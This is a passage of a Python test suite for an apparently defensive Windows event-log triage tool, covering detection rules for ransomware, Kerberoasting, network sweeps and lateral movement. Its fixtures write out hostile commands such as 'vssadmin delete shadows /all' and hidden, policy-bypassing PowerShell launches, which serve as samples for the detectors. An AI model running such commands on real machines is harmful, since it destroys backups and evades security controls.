        from rules import RULES
        for r in RULES:
            if r['test'].__module__=='rules_more':
                self.assertIn(f"'{r['id']}'",text)
        for s in rules_more.SEQUENCES:
            self.assertIn(f"'{s['id']}'",text)
            self.assertTrue(s['why'].endswith('.') and s['check'].endswith('.'))
    def test_files_with_a_new_ending(self):
        names=lambda end,folders=3:[ev(FILE,image='C:\\x\\a.exe',targetfilename=f'C:\\d{i%folders}\\f{i}.docx{end}',t=i) for i in range(25)]
        self.assertIn('RL75',ids(*names('.zzlock')))
        self.assertNotIn('RL75',ids(*names('.bak')))
        self.assertNotIn('RL75',ids(*names('')))
    def test_notes(self):
        notes=lambda name:[ev(FILE,image='C:\\x\\a.exe',targetfilename=f'C:\\d{i}\\{name}',t=i) for i in range(5)]
        self.assertIn('RL76',ids(*notes('HOW_TO_RECOVER_FILES.txt')))
        self.assertNotIn('RL76',ids(*notes('readme.txt')))
        self.assertNotIn('RL76',ids(*notes('help-about.png')))
    def test_many_machines(self):
        login=lambda i,who='ana':native.auth(i,f'h{i}',f'2026-10-01T12:00:0{i}+00:00',who,'10.0.0.1',True,'Security',str(i),'','3')
        self.assertIn('RL120',ids(*map(login,range(5))))
        self.assertNotIn('RL120',ids(*map(login,range(4))))
        self.assertNotIn('RL120',ids(*(login(i,'pc$') for i in range(9))))
    def test_tickets(self):
        ask=lambda i,kind='0x17':ev('Kerberos service ticket',channel='security',servicename=f's{i}',ticketencryptiontype=kind,status='0x0',targetusername='ana',t=i)
        self.assertIn('RL122',ids(*map(ask,range(4))))
        self.assertNotIn('RL122',ids(*(ask(i,'0x12') for i in range(9))))
    def test_many_machines_asked_for(self):
        ask=lambda i,who='ana@LAB':sec('Kerberos service ticket',servicename=f'PC{i}$',ticketencryptiontype='0x12',status='0x0',targetusername=who,sourceip='10.0.0.1',t=i)
        self.assertIn('RL152',ids(*map(ask,range(8))))
        self.assertNotIn('RL152',ids(*map(ask,range(7))))
        self.assertNotIn('RL152',ids(*(ask(i,'PC9$@LAB') for i in range(20))))
    def test_engine_start_is_not_a_second_lead(self):
        cmd='powershell -w hidden -ep bypass -file a.ps1'
        t=table(run(cmd,image=PS),ev('Script engine started',channel='powershell',image='powershell.exe',commandline=cmd,t=1))
        self.assertEqual([h['rule'] for h in analyze(t)].count('RL67'),1)
    def test_short_lived_account(self):
        a,b=(ev(k,channel='security',targetusername='eve',t=t) for k,t in (('Account created',0),('Account deleted',300)))
        self.assertIn('RL123',ids(a,b))
        self.assertNotIn('RL123',ids({**b,'time':'2026-10-01T11:00:00+00:00'},a))
    def test_lockouts(self):
        lock=lambda i:ev('Account locked',channel='security',targetusername=f'u{i}',t=i)
        self.assertIn('RL125',ids(*map(lock,range(4))))
        self.assertNotIn('RL125',ids(*map(lock,range(3))))
    def test_sweep(self):
        go=lambda i,net='10.0.0.':ev('Connection',image='C:\\x\\a.exe',destinationip=f'{net}{i}',destinationport='445',initiated='true',t=i)
        self.assertIn('RL126',ids(*map(go,range(1,10))))
        self.assertNotIn('RL126',ids(*(go(i,'203.0.113.') for i in range(1,10))))

class SigmaWords(unittest.TestCase):
    def test_plain_and_wildcards_agree(self):
        def says(key,value,text):
            return sigma.test(key,value)({'fields':{'x':text}})
        for key,value,text,want in (('x','ABC','abc',True),('x','abc','abcd',False),('x|contains','b','ABC',True),('x|startswith',['x','a'],'ABC',True),
                                    ('x|endswith','\\cmd.exe','C:\\CMD.exe',True),('x|contains','a*c','zabbbcz',True),('x','a?c','abc',True),('x|contains|all',['a','z'],'abc',False),
                                    ('x|contains|cased','B','abc',False),('x',['','a'],'',True),('x','\\*','*',True),('x','\\*','a',False),('x|contains',['q','a*c'],'abc',True)):
            with self.subTest((key,value,text)):
                self.assertEqual(says(key,value,text),want)

class Fast(Folder):
    @unittest.skipUnless(evidence.fast_reader(),'the optional Rust reader is not built')
    def test_same_answers(self):
        log=Log()
        for i in range(6):
            log.event(1,start(i+1,i,'C:\\a\u00e9\U0001f600.exe','x "y" \\ <z>\n'))
        log.event(7045,{'ServiceName':'a','ImagePath':'b'},provider='Service Control Manager')
        log.event(999,{'a':'b'})
        whole=log.bytes()
        bare=Log(bare=True)
        for i in range(4):
            bare.event(1,start(i+1,i,'C:\\a.exe','a'))
        sys.path.insert(0,str(Path(__file__).with_name('fast')))
        import same
        tool=evidence.fast_reader()
        for i,raw in enumerate((whole,bare.bytes(),whole[:4096+700],whole[:5000]+b'\xff'*40+whole[5040:])):
            self.assertEqual(same.compare(self.file(f'{i}.evtx',raw),raw,tool)[0],'')

class Page(Folder):
    QUESTIONS=('name=cmd.exe','ana','name=cmd*','kind="DNS query"','dst=public','dst=private','ip=10.0.0.0/8','port>1000','port!=443 kind=Connection','cmd~"-enc\\s"',
               'name=cmd.exe or port=443','(ana or ben) not name=cmd.exe','after:2026-10-01T12:03','before:2026-10-01T12:01','hour=12 day=thu','c:\\windows\\system32',
               'kind=Connection | count dst','* | count name,kind','* | rare name | min 2','site=example.co.uk','* | count folder','length>5','parentname=*','parentname=explorer.exe',
               'level=high','rule=RL*','nmae=x','(ana','ana )','* | nonsense','port>x','*','','name=cmd.exe,powershell.exe','date=2026-10-01','"cmd /c"','log=sysmon','id=1','n=3','ext=exe','time>=2026-10-01T12:04','account:lab')
    def test_page_and_command_line_agree(self):
        import re, shutil
        from investigate import report_html
        if not shutil.which('node'):
            self.skipTest('node is not installed')
        t=table(run('cmd /c dir',user='LAB\\ana',parentimage='C:\\Windows\\explorer.exe',guid='{00000000-0000-4000-8000-000000000001}'),
                run('powershell -enc x',image=PS,user='LAB\\ben',guid='{00000000-0000-4000-8000-000000000002}',parent='{00000000-0000-4000-8000-000000000001}',t=60),
                ev('Connection',image=PS,destinationip='8.8.8.8',destinationport='443',t=120),ev('Connection',image=PS,destinationip='10.0.0.5',destinationport='8080',t=180),
                ev('DNS query',image=PS,queryname='a.b.example.co.uk',t=240),run('vssadmin delete shadows /all',t=300),
                ev('File created/overwritten',image='C:\\a b\\x.exe',targetfilename='C:\\t\\y.EXE',t=360))
        hits=analyze(t)
        page=report_html(dict(source='a',sha256='b',ignored=0,findings=hits),t,True)
        data=json.loads(re.search(r'id="data">(.*?)</script>',page,re.S)[1])
        c=query.Case(t,hits)
        asked=[]
        for q in self.QUESTIONS:
            try:
                r,_=query.run(c,q)
                want=sorted(['|'.join(x[0]).lower(),x[2]] for x in r.rows) if isinstance(r,query.Table) else sorted(e['event'] for e in r)
            except ValueError:
                want='refused'
            asked.append([q,want])
        self.assertEqual(sum(w=='refused' for _,w in asked),5)
        p=self.file('agree.json',json.dumps(dict(rows=data['rows'],hits=data['findings'],questions=asked)))
        r=subprocess.run(['node','test_ui.cjs',str(p)],capture_output=True,text=True,encoding='utf8',cwd=Path(__file__).parent)
        self.assertIn('searches agree',r.stdout,r.stderr[-1500:])

class Good(unittest.TestCase):
    def test_same_and_new(self):
        import compare
        write=lambda image,user='a',t=0:ev('Registry value',image=image,targetobject='HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x',details=f'C:\\Users\\{user}\\x12.exe',t=t)
        good=table(write('C:\\a\\setup.exe'),run('cmd /c dir'))
        case=table(write('C:\\a\\setup.exe','b'),run('cmd /c dir',t=1),run('x',image='C:\\a\\new.exe',t=2),run('vssadmin delete shadows /all',t=3))
        k=compare.Known(good,analyze(good))
        keep,r=compare.review(k,case,analyze(case))
        self.assertEqual([h['rule'] for h in r['expected']],['RL02'])
        self.assertEqual([h['rule'] for h in keep],['RL15'])
        self.assertEqual([x['event'] for x in r['fresh']['program']],[3])
        self.assertNotIn('start-up setting',r['fresh'])
        c=query.Case(case,keep,new=compare.new_records(k,case))
        self.assertEqual(numbers(c,'new=program'),[3])
    def test_high_leads_stay_and_are_told(self):
        import compare
        same=table(run('vssadmin delete shadows /all'))
        keep,r=compare.review(compare.Known(same,analyze(same)),same,analyze(same))
        self.assertEqual([h['rule'] for h in keep],['RL15'])
        self.assertIn('1 high lead',' '.join(r['compared']))
    def test_missing_kinds_are_told(self):
        import compare
        r=compare.review(compare.Known(table(run('x')),[]),table(ev('DNS query',image='a',queryname='x.example')),[])[1]
        self.assertIn('site looked up',r['compared'][-1])

class Together(unittest.TestCase):
    G='{00000000-0000-4000-8000-00000000000%d}'
    def test_small_things_add_up(self):
        bad='C:\\Users\\a\\x\\tool.exe'
        rows=[run('tool',image=bad,guid=self.G%1),run('whoami',image='C:\\Windows\\System32\\whoami.exe',guid=self.G%2,parent=self.G%1,t=1),
              ev('Connection',image=bad,guid=self.G%1,destinationip='8.8.8.8',destinationport='8443',initiated='true',t=2),
              ev('File created/overwritten',image=bad,guid=self.G%1,targetfilename='C:\\Users\\a\\x\\b.exe',t=3),
              ev('DNS query',image=bad,guid=self.G%1,queryname='a.example',t=4)]
        self.assertIn('RL131',ids(*rows))
        self.assertNotIn('RL131',ids(*rows[:2]))
        apart=[{**e,'guid':self.G%(i+3),'parent':''} for i,e in enumerate(rows)]
        self.assertNotIn('RL131',ids(*apart))
    def move(self,who='ana',delay=20,address='10.0.0.1'):
        return table(run('x',image='C:\\Tools\\a.exe',host='pc1',guid=self.G%1),
            ev('Connection',image='C:\\Tools\\a.exe',host='pc1',guid=self.G%1,sourceip='10.0.0.1',destinationip='10.0.0.2',destinationport='135',initiated='true',t=10),
            ev('Connection',image='C:\\b.exe',host='pc2',guid=self.G%2,sourceip='10.0.0.2',destinationip='10.0.0.9',destinationport='443',initiated='true',t=1),
            native.auth(4,'pc2','2026-10-01T12:00:11+00:00',who,address,True,'Security','4','','3'),
            run('cmd /c a',host='pc2',parentimage='C:\\Windows\\System32\\wbem\\WmiPrvSE.exe',guid=self.G%3,t=11+delay))
    def test_moves(self):
        hits=analyze(self.move())
        hit=next(h for h in hits if h['rule']=='RL132')
        self.assertEqual((hit['evidence'],hit['hosts']),([2,4,5],['pc1','pc2']))
        # What ran on the second machine belongs to the same story.
        self.assertEqual({h['story'] for h in hits if h['rule'] in ('RL31','RL132')},{hit['story']})
        for other in (self.move('pc1$'),self.move(delay=900),self.move(address='10.0.0.77')):
            self.assertNotIn('RL132',{h['rule'] for h in analyze(other)})

class SigmaIndex(unittest.TestCase):
    def test_same_as_trying_every_rule(self):
        import random
        r=random.Random(1)
        names=['a.exe','b.exe','']
        rules=[]
        for i in range(300):
            part=lambda:{r.choice(['Image|endswith','CommandLine|contains','User','CommandLine|contains|all','Image']):r.choice(['a.exe','b',['a','b'],['x','a.exe'],None])for _ in range(r.randint(1,2))}
            detection={'s1':part(),'s2':r.choice([part(),[part(),part()],['a','zz']]),'f':part(),
                       'condition':r.choice(['s1','s1 and not f','s1 or s2','1 of s*','all of s*','not s1','s1 and (s2 or f)','2 of them','not s1 and s2'])}
            try:
                rules.append(sigma.compile_rule(dict(id=str(i),title=str(i),logsource=dict(category='process_creation',product='windows'),detection=detection)))
            except sigma.Unsupported:
                pass
        self.assertGreater(len(rules),250)
        self.assertGreater(sum(bool(x['group']) for x in rules),100)
        index=sigma.Index(rules)
        from rules import View
        for i in range(200):
            e=run(r.choice(['','a b','x','zz','b a.exe']),image=r.choice(names),user=r.choice(['a','b','x','']))
            want=[x['id'] for x in rules if x['test'](View(e))]
            self.assertEqual([x['id'] for x in index.find(e) if x['test'](View(e))],want)

class CommandLine(Folder):
    def test_version_is_the_same_everywhere(self):
        import rootline
        here=Path(__file__).parent
        for name in ('ui/layout.html','MANUAL.md','debian/changelog','fast/Cargo.toml'):
            self.assertIn(rootline.VERSION,(here/name).read_text(encoding='utf8')[:1500],name)
    def call(self,*a):
        return subprocess.run([sys.executable,'-B',str(Path(__file__).with_name('rootline.py')),*map(str,a)],capture_output=True,text=True,encoding='utf8')
    def test_search_hunt_and_files(self):
        x=Path(__file__).with_name('windows.xml')
        out=self.dir/'o.csv'
        self.assertIn('fetch.exe',self.call(x,'--search','kind=Start | count name').stdout)
        self.assertIn('1 rows written',self.call(x,'--search','kind=Connection','--csv',out).stdout)
        self.assertEqual(len(out.read_text().splitlines()),2)
        self.assertEqual(self.call(x,'--search','kind=Connection','--csv',out).returncode,2)
        self.assertEqual(json.loads(self.call(x,'--hunt','pairs','--json').stdout)[0]['count'],1)
        self.assertIn('did you mean',self.call(x,'--search','nmae=x').stderr.lower())
        self.assertIn('0 records',self.call(x,'--search','*','--to','2020-01-01').stdout)
        self.assertIn('beacons',self.call('--hunts').stdout)
        out=self.call(x,'--known',x).stdout
        self.assertIn('Compared with 5 records',out)
        self.assertNotIn('NEW since',out)

if __name__=='__main__':
    unittest.main()
